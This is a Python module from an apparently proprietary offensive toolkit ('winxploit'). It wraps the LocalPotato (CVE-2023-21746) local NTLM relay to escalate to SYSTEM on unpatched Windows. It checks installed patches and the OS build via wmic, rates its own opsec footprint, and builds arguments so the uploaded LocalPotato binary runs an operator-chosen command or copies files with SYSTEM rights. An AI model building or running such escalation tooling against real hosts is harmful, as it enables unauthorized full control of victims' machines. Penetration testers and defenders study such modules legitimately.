"""
winxploit.modules.escalation.potato.local_potato - LocalPotato (CVE-2023-21746)
================================================================================

Implements the LocalPotato privilege escalation technique which exploits
a vulnerability in Windows local NTLM authentication to relay credentials
from a privileged process without requiring SeImpersonatePrivilege.

**Mechanism**: LocalPotato abuses the local NTLM authentication flow
(CVE-2023-21746) by intercepting and relaying authentication between a
client connection and a privileged server endpoint.  Unlike other Potato
variants, it does **not** require SeImpersonatePrivilege, making it
applicable in scenarios where traditional Potato attacks fail.

.. note::

    This vulnerability was patched in the January 2023 Windows Update
    (KB5022282, KB5022286, KB5022291, KB5022303).  It is only effective
    on unpatched systems.

Affected OS: Windows 10 (1809+), Windows 11, Windows Server 2019/2022
(unpatched).

MITRE ATT&CK: T1134.001 (Access Token Manipulation: Token Impersonation)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from typing import Any

from winxploit.core.module_base import (
    OpsecRating,
    OptionType,
    Reliability,
)
from winxploit.core.module_result import CheckResult
from winxploit.modules.escalation.potato.base import PotatoModuleBase


class LocalPotato(PotatoModuleBase):
    """LocalPotato privilege escalation via CVE-2023-21746 local NTLM
    authentication relay.

    Unique among Potato variants in that it does **not** require
    SeImpersonatePrivilege.  Instead, it exploits a flaw in the local
    NTLM authentication handshake to relay credentials from a privileged
    process.

    Only effective on systems that have not applied the January 2023
    patch (KB5022282 and related KBs).
    """

    # -- Module metadata ---------------------------------------------------

    name = "escalation/potato/local_potato"
    description = (
        "LocalPotato (CVE-2023-21746) -- local NTLM authentication "
        "relay for SYSTEM escalation without SeImpersonate"
    )
    authors = ["@decoder_it", "@splinter_code", "Hackchive Labs"]
    references = [
        "CVE-2023-21746",
        "https://decoder.cloud/2023/01/13/localpotato-when-swapping-the-context-leads-you-to-system/",
        "https://github.com/decoder-it/LocalPotato",
        "https://attack.mitre.org/techniques/T1134/001/",
    ]
    mitre_attack = ["T1134.001"]
    required_privileges: list[str] = []  # No SeImpersonate needed
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Binary upload to target filesystem",
        "Process creation (LocalPotato executable)",
        "Local NTLM authentication (loopback)",
    ]
    reliability = Reliability.STABLE
    affected_os = [
        "Windows 10 (1809+, unpatched)",
        "Windows 11 (unpatched)",
        "Windows Server 2019 (unpatched)",
        "Windows Server 2022 (unpatched)",
    ]

    variant_name = "local_potato"
    variant_binary = "LocalPotato.exe"

    # Patches that block this CVE
    _blocking_patches = ["KB5022282", "KB5022286", "KB5022291", "KB5022303"]

    # -- Options -----------------------------------------------------------

    def _register_options(self) -> None:
        super()._register_options()
        self.register_option(
            name="SOURCE_FILE",
            description="Source file to read (for file-based exploitation mode)",
            option_type=OptionType.PATH,
            required=False,
        )
        self.register_option(
            name="DEST_FILE",
            description="Destination file to write (for file-based exploitation mode)",
            option_type=OptionType.PATH,
            required=False,
        )

    # -- Check -------------------------------------------------------------

    async def check(self, session: Any) -> CheckResult:
        """Check if CVE-2023-21746 is likely exploitable.

        Unlike other Potato variants, this does NOT require
        SeImpersonatePrivilege.  Instead, we check for the blocking
        patches.
        """
        try:
            # Check for blocking patches
            stdout, _, _ = await self._exec(
                session,
                'wmic qfe list brief /format:table',
            )
            if stdout:
                for patch_kb in self._blocking_patches:
                    if patch_kb in stdout:
                        return CheckResult.not_vulnerable(
                            details=(
                                f"Patch {patch_kb} is installed; "
                                f"CVE-2023-21746 is remediated."
                            ),
                        )

            # Check OS build is within range
            build_stdout, _, _ = await self._exec(
                session, "wmic os get BuildNumber /value"
            )
            if build_stdout:
                for line in build_stdout.splitlines():
                    if "BuildNumber=" in line:
                        build = int(line.split("=")[1].strip())
                        if build < 17763:  # < 1809
                            return CheckResult.not_vulnerable(
                                details=(
                                    f"OS build {build} is < 1809; "
                                    f"LocalPotato is not applicable."
                                ),
                            )

            return CheckResult.likely_vulnerable(
                confidence=0.80,
                details=(
                    "No blocking patches detected; "
                    "CVE-2023-21746 (LocalPotato) may be exploitable.  "
                    "Note: SeImpersonatePrivilege is NOT required."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}",
            )

    # -- Command args ------------------------------------------------------

    def _build_command_args(self) -> str:
        """Build LocalPotato command-line arguments."""
        command = self.get_option("COMMAND")
        source_file = self.get_option("SOURCE_FILE")
        dest_file = self.get_option("DEST_FILE")

        args = [
            f'-cmd "{command}"',
        ]

        if source_file:
            args.append(f'-src "{source_file}"')

        if dest_file:
            args.append(f'-dst "{dest_file}"')

        return " ".join(args)
